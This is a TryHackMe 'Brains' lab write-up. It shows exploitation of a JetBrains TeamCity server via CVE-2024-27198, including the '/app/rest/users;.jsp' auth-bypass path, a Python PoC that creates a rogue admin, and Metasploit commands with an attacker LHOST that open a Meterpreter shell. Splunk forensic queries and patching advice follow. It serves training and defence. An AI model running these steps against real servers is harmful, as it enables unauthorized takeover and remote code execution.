# Brains - TryHackMe

- **Platform:** TryHackMe
- **Difficulty:** Easy
- **Category:** Boot2Root & Incident Response (CVE-2024-27198 / Splunk)
- **Tools:** Nmap, Python PoC, Metasploit Framework (`multi/http/jetbrains_teamcity_rce_cve_2024_27198`), Splunk

---

## 1. Reconnaissance & Enumeration

Initial port scanning identifies exposed SSH, HTTP, and a JetBrains TeamCity instance listening on port `50000`:

    nmap -sC -sV -p- --min-rate 1000 <TARGET_IP>

| Port | State | Service | Version / Details |
| :--- | :--- | :--- | :--- |
| `22/tcp` | open | ssh | OpenSSH |
| `80/tcp` | open | http | Apache / Web Service |
| `50000/tcp` | open | http | JetBrains TeamCity (`2023.11.3` / vulnerable build prior to `2023.11.4`) |

Inspecting the web interface on `http://<TARGET_IP>:50000` ("About" / footer metadata) confirms a vulnerable **JetBrains TeamCity** version susceptible to **CVE-2024-27198** (Authentication Bypass leading to Remote Code Execution).

---

## 2. Initial Access & Exploitation (CVE-2024-27198)

### Stage 1: Administrative Account Creation (Python PoC)
Using a custom Python proof-of-concept exploit targeting the semicolon path-parsing authentication bypass (`/app/rest/users;.jsp`), a rogue administrator user is registered on the TeamCity instance:

    python3 exploit.py -u http://<TARGET_IP>:50000

- **Result:** Valid administrative credentials (`<ADMIN_USER>:<REDACTED_PASSWORD>`) and an API access token are generated, granting full access to the TeamCity web dashboard and projects.

### Stage 2: Remote Code Execution via Metasploit
To obtain an interactive shell on the underlying host, Metasploit's dedicated TeamCity RCE module is configured and executed:

    msf6 > use exploit/multi/http/jetbrains_teamcity_rce_cve_2024_27198
    msf6 exploit(multi/http/jetbrains_teamcity_rce_cve_2024_27198) > set RHOSTS <TARGET_IP>
    msf6 exploit(multi/http/jetbrains_teamcity_rce_cve_2024_27198) > set RPORT 50000
    msf6 exploit(multi/http/jetbrains_teamcity_rce_cve_2024_27198) > set LHOST <ATTACKER_IP>
    msf6 exploit(multi/http/jetbrains_teamcity_rce_cve_2024_27198) > run

- **Result:** A **Meterpreter** session opens on the target Linux host. Running `sysinfo` confirms the underlying Ubuntu server environment.

---

## 3. Post-Exploitation & Flag Retrieval

Enumerating the filesystem from the Meterpreter shell reveals two user directories under `/home`:

1. `/home/teamcity`: Contains the TeamCity service installation and configuration data.
2. `/home/ubuntu`: Contains the target user flag (`flag.txt`).

Command execution:

    meterpreter > ls /home/ubuntu
    meterpreter > cat /home/ubuntu/flag.txt

- **User Flag (`/home/ubuntu/flag.txt`):** `THM{REDACTED}`

---

## 4. Incident Investigation & Forensics (Blue Team / Splunk)

Switching to the defensive investigation phase, **Splunk** (`http://<TARGET_IP>:8000`) is used to reconstruct the intrusion timeline and identify attacker artifacts across ingested host and application logs (`index=*`).

### Stage 1: Attacker IP & Rogue Admin Creation
Querying TeamCity HTTP and activity logs isolates the authentication bypass request targeting `/app/rest/users;.jsp` and the subsequent administrative user registration:

    index=* "users;.jsp" OR "Create user"

- **Artifact Identified:** Source IP (`<ATTACKER_IP>`) and unauthorized `SYSTEM_ADMIN` account name (`<ROGUE_ADMIN_USER>`).

### Stage 2: Malicious Plugin Upload Analysis
Investigating plugin deployment events within TeamCity logs reveals the archive uploaded by the compromised admin account to achieve Remote Code Execution:

    index=* "plugin" ".zip"

- **Artifact Identified:** Malicious server plugin archive (`<REDACTED_PLUGIN>.zip`) uploaded via the TeamCity administrative panel.

### Stage 3: Post-Exploitation Package Installation
Inspecting Linux package manager logs (`dpkg.log`) in Splunk uncovers unauthorized software installed by the threat actor after gaining shell access:

    index=* sourcetype=dpkg "install"

- **Artifact Identified:** Unauthorized package (`<REDACTED_PACKAGE>`) installed post-compromise.

---

## 5. Remediation & Defensive Takeaways

- **Patch Management:** Upgrade JetBrains TeamCity immediately to version **2023.11.4** or later to fix the URL path normalization flaw in CVE-2024-27198.
- **Network Segmentation:** Isolate CI/CD build servers (`50000/tcp`) behind a VPN or internal network allowlist so administrative interfaces are never exposed directly.
- **SIEM Detection (Splunk):** Monitor TeamCity HTTP access logs (`teamcity-server.log`) for anomalous `POST` requests containing `;.jsp` against `/app/rest/users` and alert on unauthorized `SYSTEM_ADMIN` account creation or malicious plugin uploads.
